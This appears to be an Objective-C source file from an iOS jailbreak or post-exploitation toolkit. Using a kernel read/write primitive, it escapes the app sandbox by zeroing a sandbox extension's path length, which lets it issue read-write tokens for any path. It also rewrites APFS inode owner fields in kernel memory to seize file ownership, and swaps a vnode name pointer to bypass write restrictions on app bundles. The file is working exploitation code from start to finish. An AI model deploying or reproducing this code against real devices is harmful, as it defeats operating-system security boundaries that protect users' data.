#import "sandbox_token.h"

#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <limits.h>
#import <mach/mach_time.h>
#import <stdlib.h>
#import <string.h>
#import <sys/sysctl.h>
#import <unistd.h>

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

static const char *const kReadWriteClass = "com.apple.app-sandbox.read-write";

// Sandbox kext layout (com.apple.security.sandbox, iOS 27.0 - 27.2.1):
//   sandbox + 0x10            extension set
//   set + 8 * (0..8)          class buckets (djb2(class) % 9)
//   class node  {next, extension list, class name}
//   extension   +0x00 next, +0x36 type (0 = file), +0x40 path, +0x48 length
static const uint64_t kSandboxExtensionSetOffset = 0x10;
static const unsigned kExtensionBucketCount = 9;
static const uint64_t kClassNodeListOffset = 0x08;
static const uint64_t kExtensionTypeOffset = 0x36;
static const uint64_t kExtensionPathOffset = 0x40;
static const uint64_t kExtensionLengthOffset = 0x48;
static const unsigned kMaximumListLength = 4096;

static uint64_t ElapsedMilliseconds(uint64_t start) {
    mach_timebase_info_data_t timebase;
    mach_timebase_info(&timebase);
    return (uint64_t)((__uint128_t)(mach_absolute_time() - start) *
        timebase.numer / timebase.denom / 1000000ULL);
}

typedef struct {
    krw_log_block_t logger;
    NSString *failure;
    unsigned reads;
} SandboxWalk;

static void Log(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void Log(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    NSString *line = [[NSString alloc] initWithFormat:format
                                            arguments:arguments];
    va_end(arguments);
    if (walk->logger) walk->logger([@"[SBX] " stringByAppendingString:line]);
}

static BOOL Fail(SandboxWalk *walk, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static BOOL Fail(SandboxWalk *walk, NSString *format, ...) {
    va_list arguments;
    va_start(arguments, format);
    walk->failure = [[NSString alloc] initWithFormat:format
                                           arguments:arguments];
    va_end(arguments);
    Log(walk, @"FAIL %@", walk->failure);
    return NO;
}

// Use the CPU's address-width/tag configuration, not a fixed PAC bit mask.
static uint64_t Strip(uint64_t pointer) {
    register uint64_t address __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(address)); // XPACD X0, also in arm64 builds.
    return address;
}

static BOOL IsKernelPointer(uint64_t pointer) {
    uint64_t untagged = pointer | 0x0f00000000000000ULL;
    return untagged >= 0xfffffe0000000000ULL &&
        untagged < 0xfffffffffffff000ULL;
}

static BOOL Read(SandboxWalk *walk, uint64_t address, void *out, size_t size,
                 const char *what) {
    if (!IsKernelPointer(address)) {
        return Fail(walk, @"%s: 0x%llx is not a kernel address", what, address);
    }
    ++walk->reads;
    if (krw_kreadbuf(address, out, size) != KRWStatusOK) {
        return Fail(walk, @"%s: read 0x%llx failed: %@", what, address,
                    krw_last_error());
    }
    return YES;
}

static BOOL ReadPointer(SandboxWalk *walk, uint64_t address, uint64_t *out,
                        const char *what) {
    uint64_t raw = 0;
    if (!Read(walk, address, &raw, sizeof raw, what)) return NO;
    *out = Strip(raw);
    return YES;
}

// proc of this process, by walking allproc (newest first).
//
// A slow chip needs seconds per kernel read, so the walk can take minutes and
// a process ahead of the cursor may exit meanwhile. Its freed entry reads as
// zeroes, which looks like the end of the list. The walk therefore keeps the
// last live entry and reads its link again before believing an end. The
// address is kept for the life of this process and confirmed with one read.
static uint64_t gSelfProc;
static int32_t gSelfProcPid;

static BOOL FindSelfProc(SandboxWalk *walk, const KRWProcessLayout *layout,
                         uint64_t slide, uint64_t *procOut) {
    const int32_t self = getpid();
    if (gSelfProc && gSelfProcPid == self) {
        int32_t pid = -1;
        if (!Read(walk, gSelfProc + layout->procPidOffset, &pid, sizeof pid,
                  "p_pid")) return NO;
        if (pid == self) {
            *procOut = gSelfProc;
            Log(walk, @"proc 0x%llx pid %d (remembered)", gSelfProc, pid);
            return YES;
        }
        gSelfProc = 0;
    }

    static const unsigned kMaximumRewinds = 24;
    uint64_t proc = 0;
    uint64_t previous = 0;
    unsigned rewinds = 0;
    if (!ReadPointer(walk, layout->allproc + slide, &proc, "allproc")) return NO;
    for (unsigned i = 0; i < kMaximumListLength; ++i) {
        uint64_t next = 0;
        int32_t pid = -1;
        const BOOL readable = proc && IsKernelPointer(proc);
        if (readable) {
            // Link first, pid second: the second read is at a higher address
            // and costs one carrier instead of two.
            if (!ReadPointer(walk, proc, &next, "p_list.le_next")) return NO;
            if (!Read(walk, proc + layout->procPidOffset, &pid, sizeof pid,
                      "p_pid")) return NO;
            if (pid == self) {
                gSelfProc = proc;
                gSelfProcPid = self;
                *procOut = proc;
                Log(walk, @"proc 0x%llx pid %d (entry %u of allproc, %u rewind(s))",
                    proc, pid, i, rewinds);
                return YES;
            }
            if (pid > 0 && next && IsKernelPointer(next)) {
                previous = proc;
                proc = next;
                continue;
            }
        }

        // End of the list, or an entry that went away under the cursor.
        if (++rewinds > kMaximumRewinds) break;
        uint64_t again = 0;
        const uint64_t link = previous ? previous : layout->allproc + slide;
        if (!ReadPointer(walk, link, &again, "allproc link")) return NO;
        if (again == proc) {
            if (readable && pid == 0 && next == 0) {
                return Fail(walk, @"pid %d is not on allproc (%u entries)",
                            self, i + 1);
            }
            if (!previous) break;
            // The last live entry is gone as well: start over.
            Log(walk, @"allproc entry %u went away, starting over", i);
            previous = 0;
            if (!ReadPointer(walk, layout->allproc + slide, &proc,
                             "allproc")) return NO;
            continue;
        }
        Log(walk, @"allproc entry %u went away (pid %d), relinked", i, pid);
        proc = again;
    }
    return Fail(walk, @"allproc kept changing, pid %d not reached", self);
}

// The consumed extension for `path`: a file extension whose stored path has
// exactly this length and these bytes.
static BOOL FindExtension(SandboxWalk *walk, uint64_t set, const char *path,
                          uint64_t *extensionOut) {
    const uint64_t wanted = strlen(path);
    for (unsigned bucket = 0; bucket < kExtensionBucketCount; ++bucket) {
        uint64_t node = 0;
        if (!ReadPointer(walk, set + 8 * bucket, &node, "class bucket")) {
            return NO;
        }
        for (unsigned n = 0; node && n < kMaximumListLength; ++n) {
            uint64_t extension = 0;
            if (!ReadPointer(walk, node + kClassNodeListOffset, &extension,
                             "class extensions")) return NO;
            for (unsigned e = 0; extension && e < kMaximumListLength; ++e) {
                uint64_t fields[2] = {0, 0};  // path pointer, length
                uint8_t type = 0xff;
                if (!Read(walk, extension + kExtensionTypeOffset, &type, 1,
                          "extension type") ||
                    !Read(walk, extension + kExtensionPathOffset, fields,
                          sizeof fields, "extension path")) return NO;
                if (type == 0 && fields[1] == wanted) {
                    char stored[PATH_MAX] = {0};
                    uint64_t storedPath = Strip(fields[0]);
                    if (wanted < sizeof stored &&
                        Read(walk, storedPath, stored, (size_t)wanted,
                             "extension path bytes") &&
                        !memcmp(stored, path, (size_t)wanted)) {
                        *extensionOut = extension;
                        Log(walk, @"extension 0x%llx bucket %u length %llu",
                            extension, bucket, wanted);
                        return YES;
                    }
                    if (walk->failure) return NO;
                }
                if (!ReadPointer(walk, extension, &extension,
                                 "extension next")) return NO;
            }
            if (!ReadPointer(walk, node, &node, "class next")) return NO;
        }
    }
    return Fail(walk, @"own container extension not found in the set");
}

// Clear the extension's path length with the zero carrier only.
//
// The unsigned-max carrier must not be used on this record: it treats
// target-0x1f0 as an object and reads fields of it, which lands in a
// neighbouring heap allocation with a different MTE tag and faults. The zero
// carrier touches exactly the eight target bytes. The original length is
// therefore never written back; releasing the extension handle afterwards
// makes the kernel unlink and free the whole record instead.
static BOOL ClearLength(SandboxWalk *walk, uint64_t extension) {
    const uint64_t address = extension + kExtensionLengthOffset;
    if (krw_kzero64(address) != KRWStatusOK) {
        return Fail(walk, @"length clear failed: %@", krw_last_error());
    }
    // The zero program can finish its store after the load returns (seen as
    // a stale readback on iPhone12,1/24B156), so a non-zero readback is
    // retried after a pause, and the clear is issued once more.
    uint64_t check = ~0ULL;
    for (int attempt = 0; attempt < 4; ++attempt) {
        if (!Read(walk, address, &check, sizeof check, "length readback")) {
            return NO;
        }
        if (check == 0) return YES;
        usleep(900 * 1000);
        if (attempt != 1) continue;
        // The native A13 zero carrier completes as a valid program, and its
        // completion can publish a small parser value into the word it just
        // cleared (iPhone12,1/24B156: 0x4447). The engine's buffer write has
        // an exact-zero route for that case. It is only safe here without
        // memory tagging, for the reason given above.
        int tagging = 0;
        size_t size = sizeof tagging;
        sysctlbyname("hw.optional.arm.FEAT_MTE", &tagging, &size, NULL, 0);
        const uint64_t zero = 0;
        int status = tagging ? krw_kzero64(address) :
            krw_kwritebuf(address, &zero, sizeof zero);
        if (status != KRWStatusOK) {
            return Fail(walk, @"length clear failed: %@", krw_last_error());
        }
    }
    return Fail(walk, @"length readback 0x%llx after clear", check);
}

NSDictionary<NSString *, NSString *> *krw_sandbox_issue_tokens(
    NSArray<NSString *> *paths, krw_log_block_t logger, NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    NSMutableDictionary<NSString *, NSString *> *tokens =
        [NSMutableDictionary dictionary];
    const uint64_t start = mach_absolute_time();

    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        Fail(walk, @"kernel read/write or the process layout is unavailable");
        if (failure) *failure = walk->failure;
        return nil;
    }

    // 1. An ordinary extension for a directory this process already owns.
    char resolved[PATH_MAX];
    NSString *temporary = [NSTemporaryDirectory()
        stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    size_t ownLength = strlen(own);
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/') {
        ownPath[--ownLength] = 0;
    }
    char *ownToken = sandbox_extension_issue_file(kReadWriteClass, ownPath, 0);
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    if (handle < 0) {
        Fail(walk, @"could not consume an extension for %s (errno %d)",
             ownPath, errno);
        if (failure) *failure = walk->failure;
        return nil;
    }
    Log(walk, @"own extension consumed for %s (handle %lld)", ownPath, handle);

    // 2. Fast kernel I/O for the walk.
    BOOL openedSession = NO;
    if (krw_ext_bulk_useful() &&
        krw_kread_bulk_session_begin() == KRWStatusOK) {
        openedSession = YES;
    }

    uint64_t proc = 0, ro = 0, backref = 0, cred = 0, label = 0, sandbox = 0;
    uint64_t set = 0, extension = 0;
    BOOL patched = NO;
    BOOL located =
        FindSelfProc(walk, &layout, info.kernelSlide, &proc) &&
        ReadPointer(walk, proc + layout.procROOffset, &ro, "p_proc_ro") &&
        ReadPointer(walk, ro, &backref, "proc_ro backref");
    if (located && (backref | 0x0f00000000000000ULL) !=
            (proc | 0x0f00000000000000ULL)) {
        located = Fail(walk, @"proc_ro backref 0x%llx != proc 0x%llx", backref,
                       proc);
    }
    located = located &&
        ReadPointer(walk, ro + layout.procROCredOffset, &cred, "p_ucred") &&
        ReadPointer(walk, cred + layout.credLabelOffset, &label, "cr_label") &&
        ReadPointer(walk, label + layout.labelSandboxOffset, &sandbox,
                    "sandbox slot") &&
        ReadPointer(walk, sandbox + kSandboxExtensionSetOffset, &set,
                    "extension set");
    if (located) {
        Log(walk, @"proc_ro 0x%llx ucred 0x%llx label 0x%llx sandbox 0x%llx set 0x%llx",
            ro, cred, label, sandbox, set);
        located = FindExtension(walk, set, ownPath, &extension);
    }

    // 3. Length zero: the extension becomes a prefix of every path.
    const BOOL dryRun = [NSProcessInfo.processInfo.arguments
        containsObject:@"--sbx-dry"];
    if (located && dryRun) {
        Log(walk, @"dry run: extension located, nothing written");
    }
    if (located && !dryRun && ClearLength(walk, extension)) {
        patched = YES;
        for (NSString *path in paths) {
            errno = 0;
            char *token = sandbox_extension_issue_file(
                kReadWriteClass, path.fileSystemRepresentation, 0);
            if (token) {
                tokens[path] = @(token);
                free(token);
                Log(walk, @"token issued for %@", path);
            } else {
                Log(walk, @"token for %@ refused (errno %d)", path, errno);
            }
        }
        // Non-destructive proof while the extension is wide open.
        DIR *directory = opendir("/private/var/mobile/Library");
        unsigned entries = 0;
        if (directory) {
            while (readdir(directory)) ++entries;
            closedir(directory);
        }
        Log(walk, @"/private/var/mobile/Library: %@",
            directory ? [NSString stringWithFormat:@"readable, %u entries",
                entries] : [NSString stringWithFormat:@"denied (errno %d)",
                errno]);
    }

    // 4. Releasing the handle frees the (now wide-open) record, so nothing
    //    of the patch outlives this call.
    if (openedSession) krw_kread_bulk_session_end();
    int released = sandbox_extension_release(handle);
    Log(walk, @"own extension released=%d patched=%d", released == 0, patched);

    Log(walk, @"%lu token(s), %u kernel reads, %llu ms",
        (unsigned long)tokens.count, walk->reads,
        ElapsedMilliseconds(start));
    if (failure) *failure = walk->failure;
    return tokens.count ? tokens : nil;
}

#pragma mark - File ownership

#import <sys/mount.h>
#import <sys/param.h>
#import <sys/stat.h>

// XNU layout used to reach a file's APFS inode from one of our descriptors.
// Unchanged from iOS 17 through 27.2.1; the proc fields were re-read in the
// 24A437 kernelcache (fp_get_noref_locked: nfiles at proc+0xe4, table at
// proc+0xf8). Every step is checked before the next pointer is followed, and
// nothing is written unless the inode number, owner, group and mode read from
// the kernel equal what fstat() reports for the same descriptor.
static const uint64_t kProcFDCountOffset = 0xe4;   // p_fd.fd_nfiles
static const uint64_t kProcFDTableOffset = 0xf8;   // p_fd.fd_ofiles
static const uint64_t kFileprocGlobOffset = 0x10;  // fp_glob
static const uint64_t kFileglobDataOffset = 0x38;  // fg_data (vnode)
static const uint64_t kVnodeDataOffset = 0xe0;     // v_data (apfs fsnode)
static const uint64_t kFsnodeInoOffset = 0x08;
static const uint64_t kFsnodeOwnerOffset = 0x80;   // uid, gid, mode16

// Name cache (for items that cannot be opened): the parent's vnode lists its
// cached children; each entry points at the child's vnode.
static const uint64_t kVnodeChildrenOffset = 0x30;     // v_ncchildren.tqh_first
static const uint64_t kNamecacheNextOffset = 0x10;     // nc_child.tqe_next
static const uint64_t kNamecacheVnodeOffset = 0x50;    // nc_vp
static const unsigned kMaximumChildren = 512;

// vnode behind one of this process's descriptors.
static BOOL VnodeForDescriptor(SandboxWalk *walk, uint64_t proc, int fd,
                               uint64_t *vnodeOut) {
    int32_t count = 0;
    uint64_t table = 0, fileproc = 0, glob = 0;
    if (!Read(walk, proc + kProcFDCountOffset, &count, sizeof count,
              "fd_nfiles")) return NO;
    if (count <= fd || count > 0x100000) {
        return Fail(walk, @"own: fd table size %d does not cover fd %d",
                    count, fd);
    }
    return ReadPointer(walk, proc + kProcFDTableOffset, &table, "fd_ofiles") &&
        ReadPointer(walk, table + 8 * (uint64_t)fd, &fileproc, "fileproc") &&
        ReadPointer(walk, fileproc + kFileprocGlobOffset, &glob, "fp_glob") &&
        ReadPointer(walk, glob + kFileglobDataOffset, vnodeOut, "fg_data");
}

// fsnode of the cached child of `parent` whose inode number is `inode`.
static BOOL ChildFsnode(SandboxWalk *walk, uint64_t parent, uint64_t inode,
                        uint64_t *fsnodeOut) {
    uint64_t entry = 0;
    if (!ReadPointer(walk, parent + kVnodeChildrenOffset, &entry,
                     "v_ncchildren")) return NO;
    for (unsigned i = 0; entry && i < kMaximumChildren; ++i) {
        uint64_t vnode = 0, fsnode = 0, head[2] = {0, 0};
        if (!ReadPointer(walk, entry + kNamecacheVnodeOffset, &vnode,
                         "nc_vp")) return NO;
        if (IsKernelPointer(vnode)) {
            if (!ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode,
                             "child v_data")) return NO;
            if (IsKernelPointer(fsnode)) {
                if (!Read(walk, fsnode, head, sizeof head, "child fsnode")) {
                    return NO;
                }
                if (head[kFsnodeInoOffset / 8] == inode) {
                    *fsnodeOut = fsnode;
                    return YES;
                }
            }
        }
        if (!ReadPointer(walk, entry + kNamecacheNextOffset, &entry,
                         "nc_child")) return NO;
    }
    return NO;
}

static BOOL OwnOne(SandboxWalk *walk, uint64_t proc, NSString *path,
                   uid_t owner, gid_t group) {
    const char *fsPath = path.fileSystemRepresentation;
    struct stat st;
    if (lstat(fsPath, &st) != 0 || S_ISLNK(st.st_mode)) {
        Log(walk, @"own: skip %@ (errno %d or symlink)", path, errno);
        return NO;
    }
    if (st.st_uid == owner && (group == (gid_t)-1 || st.st_gid == group)) {
        return YES;
    }
    struct statfs volume;
    if (statfs(fsPath, &volume) != 0 || (volume.f_flags & MNT_RDONLY) ||
        strcmp(volume.f_fstypename, "apfs") != 0) {
        Log(walk, @"own: skip %@ (read-only or not APFS)", path);
        return NO;
    }
    // An open descriptor keeps the vnode alive for the whole change. Items
    // that cannot be opened (mode 0700/0600 of another user) are found
    // through the parent directory's name cache instead; the lstat() above
    // has just put them there.
    BOOL changed = NO;
    const char *route = "descriptor";
    uint64_t vnode = 0, fsnode = 0;
    uint64_t head[2] = {0, 0}, fields[2] = {0, 0};
    int fd = open(fsPath, O_RDONLY | O_NOFOLLOW);
    int parentFD = -1;
    do {
        if (fd >= 0) {
            struct stat opened;
            if (fstat(fd, &opened) != 0 || opened.st_ino != st.st_ino ||
                opened.st_dev != st.st_dev) break;
            if (!VnodeForDescriptor(walk, proc, fd, &vnode) ||
                !ReadPointer(walk, vnode + kVnodeDataOffset, &fsnode,
                             "v_data")) break;
        } else {
            route = "name cache";
            NSString *parent = path.stringByDeletingLastPathComponent;
            parentFD = open(parent.fileSystemRepresentation,
                            O_RDONLY | O_DIRECTORY);
            struct stat again;
            if (parentFD < 0 || lstat(fsPath, &again) != 0 ||
                again.st_ino != st.st_ino) {
                Log(walk, @"own: cannot reach %@ (errno %d)", path, errno);
                break;
            }
            uint64_t parentVnode = 0;
            if (!VnodeForDescriptor(walk, proc, parentFD, &parentVnode)) break;
            if (!ChildFsnode(walk, parentVnode, st.st_ino, &fsnode)) {
                if (!walk->failure) {
                    Log(walk, @"own: %@ is not in the name cache", path);
                }
                break;
            }
        }
        if (!Read(walk, fsnode, head, sizeof head, "fsnode head") ||
            !Read(walk, fsnode + kFsnodeOwnerOffset, fields, sizeof fields,
                  "fsnode owner")) break;
        const uint64_t inode = head[kFsnodeInoOffset / 8];
        const uint32_t uid = (uint32_t)fields[0];
        const uint32_t gid = (uint32_t)(fields[0] >> 32);
        const uint16_t mode = (uint16_t)fields[1];
        if (inode != st.st_ino || uid != st.st_uid || gid != st.st_gid ||
            mode != (uint16_t)st.st_mode) {
            Fail(walk, @"own: inode layout mismatch for %@ (kernel ino %llu "
                 @"uid %u gid %u mode %o, stat ino %llu uid %u gid %u mode %o)",
                 path, inode, uid, gid, mode, (uint64_t)st.st_ino, st.st_uid,
                 st.st_gid, (uint16_t)st.st_mode);
            break;
        }
        // The group is kept so group-based access by other processes still
        // works. Group 0 moves with the owner: the qword then always exceeds
        // any small residue a zero carrier can leave (see ClearLength), which
        // the unsigned-max half of the write would otherwise keep.
        const uint32_t newGroup = group != (gid_t)-1 ? group :
            (gid ? gid : owner);
        const uint64_t value = (uint64_t)owner | ((uint64_t)newGroup << 32);
        if (krw_kwritebuf(fsnode + kFsnodeOwnerOffset, &value, sizeof value)
                != KRWStatusOK) {
            Fail(walk, @"own: write failed for %@: %@", path, krw_last_error());
            break;
        }
        struct stat after;
        changed = lstat(fsPath, &after) == 0 && after.st_uid == owner;
        Log(walk, @"own: %@ uid %u:%u -> %u:%u via %s %@", path, uid, gid,
            changed ? after.st_uid : uid, changed ? after.st_gid : gid, route,
            changed ? @"ok" : @"NOT APPLIED");
    } while (0);
    if (fd >= 0) close(fd);
    if (parentFD >= 0) close(parentFD);
    return changed;
}

NSArray<NSString *> *krw_apfs_take_ownership(NSArray<NSString *> *paths,
                                             uid_t owner, gid_t group,
                                             krw_log_block_t logger,
                                             NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    NSMutableArray<NSString *> *changed = [NSMutableArray array];
    const uint64_t start = mach_absolute_time();
    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        Fail(walk, @"kernel read/write or the process layout is unavailable");
        if (failure) *failure = walk->failure;
        return changed;
    }
    BOOL openedSession = krw_ext_bulk_useful() &&
        krw_kread_bulk_session_begin() == KRWStatusOK;
    uint64_t proc = 0;
    if (FindSelfProc(walk, &layout, info.kernelSlide, &proc)) {
        for (NSString *path in paths) {
            // A failed kernel read or a layout mismatch ends the batch.
            if (walk->failure) break;
            if (OwnOne(walk, proc, path, owner, group)) {
                [changed addObject:path];
            }
        }
    }
    if (openedSession) krw_kread_bulk_session_end();
    Log(walk, @"own: %lu of %lu path(s), %u kernel reads, %llu ms",
        (unsigned long)changed.count, (unsigned long)paths.count, walk->reads,
        ElapsedMilliseconds(start));
    if (failure) *failure = walk->failure;
    return changed;
}

#pragma mark - Path window (experimental)

static const uint64_t kVnodeNameOffset = 0xb8;     // v_name

// Raw v_name of the directory behind `fd`, checked against `expected`.
static BOOL VnodeNameSlot(SandboxWalk *walk, uint64_t proc, int fd,
                          const char *expected, uint64_t *slotOut,
                          uint64_t *rawOut) {
    uint64_t vnode = 0, raw = 0, text[2] = {0, 0};
    const size_t length = strlen(expected);
    if (length < 1 || length > 15) return NO;
    if (!VnodeForDescriptor(walk, proc, fd, &vnode) ||
        !Read(walk, vnode + kVnodeNameOffset, &raw, sizeof raw, "v_name")) {
        return NO;
    }
    if (!IsKernelPointer(Strip(raw)) ||
        !Read(walk, Strip(raw), text, sizeof text, "name text")) return NO;
    if (memcmp(text, expected, length + 1) != 0) {
        return Fail(walk, @"window: vnode+%#llx is not the name \"%s\"",
                    kVnodeNameOffset, expected);
    }
    *slotOut = vnode + kVnodeNameOffset;
    *rawOut = raw;
    return YES;
}

// The platform sandbox profile denies writes below /private/var/containers/
// Bundle to anything without the AppBundles storage entitlement; the check is
// made on the path the kernel builds from each vnode's cached name. While the
// window is open the name pointer of that directory's vnode is the one of
// /private/var/tmp, so paths below it read /private/var/containers/tmp/...
// and no longer match. Lookups still go by the real name.
//
// Only the pointer inside the vnode is written: the store also reads four
// bytes 0x40 past its target, which must stay inside the same tagged
// allocation (a vnode is 0x100 bytes; a name string is not). Both directories
// stay open for the life of the process, which pins the two vnodes.
static NSString *const kWindowDirectory = @"/private/var/containers/Bundle";
static NSString *const kWindowStandIn = @"/private/var/tmp";
static int gWindowFD = -1, gWindowStandInFD = -1;
static uint64_t gWindowSlot, gWindowOriginal, gWindowReplacement;

BOOL krw_bundle_window_is_open(void) {
    int fd = gWindowFD >= 0 ? gWindowFD :
        open(kWindowDirectory.fileSystemRepresentation, O_RDONLY | O_DIRECTORY);
    if (fd < 0) return NO;
    char seen[MAXPATHLEN] = "";
    const BOOL known = fcntl(fd, F_GETPATH, seen) == 0;
    if (fd != gWindowFD) close(fd);
    return known && strcmp(seen, kWindowDirectory.fileSystemRepresentation) != 0;
}

int krw_bundle_window(BOOL open_, uint64_t savedOriginal,
                      void (^willOpen)(uint64_t original),
                      krw_log_block_t logger, NSString **failure) {
    SandboxWalk state = {.logger = logger};
    SandboxWalk *walk = &state;
    int result = -1;
    KRWProcessLayout layout = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || !krw_process_layout(&layout)) {
        Fail(walk, @"kernel read/write or the process layout is unavailable");
        if (failure) *failure = walk->failure;
        return -1;
    }
    if (open_ && !krw_ext_clean_exact_write()) {
        // The name pointer is read by every path lookup below the
        // directory, so it may only ever hold a valid pointer or zero.
        Fail(walk, @"Writing into app bundles is not available on this "
             @"device and iOS version yet: its kernel write passes through "
             @"intermediate values that are not safe for this (issue #124).");
        if (failure) *failure = walk->failure;
        return -1;
    }
    if (gWindowFD < 0) {
        gWindowFD = open(kWindowDirectory.fileSystemRepresentation,
                         O_RDONLY | O_DIRECTORY);
    }
    if (gWindowStandInFD < 0) {
        gWindowStandInFD = open(kWindowStandIn.fileSystemRepresentation,
                                O_RDONLY | O_DIRECTORY);
    }
    if (gWindowFD < 0 || gWindowStandInFD < 0) {
        Fail(walk, @"window: cannot open %@ or %@ (errno %d)",
             kWindowDirectory, kWindowStandIn, errno);
        if (failure) *failure = walk->failure;
        return -1;
    }
    BOOL openedSession = krw_ext_bulk_useful() &&
        krw_kread_bulk_session_begin() == KRWStatusOK;
    do {
        if (!gWindowSlot) {
            uint64_t proc = 0, vnode = 0, raw = 0, unused = 0, stand = 0;
            uint64_t text[2] = {0, 0};
            const char *name =
                kWindowDirectory.lastPathComponent.fileSystemRepresentation;
            if (!FindSelfProc(walk, &layout, info.kernelSlide, &proc) ||
                !VnodeNameSlot(walk, proc, gWindowStandInFD,
                    kWindowStandIn.lastPathComponent.fileSystemRepresentation,
                    &unused, &stand) ||
                !VnodeForDescriptor(walk, proc, gWindowFD, &vnode) ||
                !Read(walk, vnode + kVnodeNameOffset, &raw, sizeof raw,
                      "v_name")) {
                if (!walk->failure) Fail(walk, @"window: names not located");
                break;
            }
            // Left open by an earlier run of the app: the name it replaced
            // was recorded before the write.
            if (raw == stand && savedOriginal) raw = savedOriginal;
            if (!IsKernelPointer(Strip(raw)) ||
                !Read(walk, Strip(raw), text, sizeof text, "name text")) {
                if (!walk->failure) Fail(walk, @"window: bad name pointer");
                break;
            }
            if (memcmp(text, name, strlen(name) + 1) != 0) {
                Fail(walk, @"window: vnode+%#llx is not the name \"%s\"",
                     kVnodeNameOffset, name);
                break;
            }
            gWindowSlot = vnode + kVnodeNameOffset;
            gWindowOriginal = raw;
            gWindowReplacement = stand;
            Log(walk, @"window: slot %#llx name %#llx stand-in %#llx",
                gWindowSlot, gWindowOriginal, gWindowReplacement);
        }
        const uint64_t value = open_ ? gWindowReplacement : gWindowOriginal;
        if (open_ && willOpen) willOpen(gWindowOriginal);
        int written = -1;
        for (int attempt = 0; attempt < 3 && written != KRWStatusOK; ++attempt) {
            written = krw_kwritebuf(gWindowSlot, &value, sizeof value);
        }
        uint64_t now = 0;
        const BOOL readBack = Read(walk, gWindowSlot, &now, sizeof now,
                                   "name slot");
        if (written != KRWStatusOK || !readBack || now != value) {
            // Never leave the slot empty or half-way: put the real name back.
            krw_kwritebuf(gWindowSlot, &gWindowOriginal,
                          sizeof gWindowOriginal);
            Fail(walk, @"window: %s failed (%d, slot %#llx): %@",
                 open_ ? "open" : "CLOSE", written, now, krw_last_error());
            break;
        }
        Log(walk, @"window: %s", open_ ? "open" : "closed");
        result = 1;
    } while (0);
    if (openedSession) krw_kread_bulk_session_end();
    if (failure) *failure = walk->failure;
    return result;
}
